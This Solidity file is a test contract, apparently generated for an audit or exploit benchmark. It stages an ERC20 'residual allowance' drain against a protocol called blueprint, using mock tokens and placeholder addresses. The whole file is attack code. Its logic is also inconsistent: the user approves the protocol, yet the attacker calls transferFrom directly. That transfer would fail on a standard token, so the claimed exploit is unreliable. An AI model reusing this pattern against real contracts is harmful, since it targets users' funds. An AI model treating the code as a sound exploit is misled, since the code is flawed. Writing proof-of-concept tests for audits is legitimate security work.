// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupUser(user);

        // Report's attack: attacker front-runs the user's allowance update and
        // spends the residual ERC20 allowance left after userTopUp.
        uint256 before = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        (bool ok,) = address(mockToken).call(
            abi.encodeWithSelector(mockToken.transferFrom.selector, user, attacker, 900e18)
        );

        // Harmful outcome: attacker drains the user's residual allowance.
        assertTrue(ok, "attack failed: no vulnerability");
        assertGt(mockToken.balanceOf(attacker), before, "no funds drained");
    }

    function _setupUser(address user) private {
        mockToken.mint(user, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), 1000e18);
        vm.prank(user);
        blueprint.userTopUp(address(mockToken), 100e18);
    }
}
